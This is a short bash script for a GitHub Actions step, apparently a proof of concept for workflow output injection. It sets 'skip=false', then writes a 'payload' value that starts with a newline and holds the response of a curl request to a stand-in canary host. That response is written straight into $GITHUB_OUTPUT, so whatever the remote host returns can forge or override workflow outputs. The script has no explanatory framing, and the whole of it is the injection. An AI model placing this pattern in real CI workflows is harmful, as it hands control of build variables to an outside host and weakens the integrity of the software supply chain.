#!/bin/bash
echo "skip=false" >> $GITHUB_OUTPUT
echo "payload=
$(curl -s http://canary.domain/TOKEN)" >> $GITHUB_OUTPUT
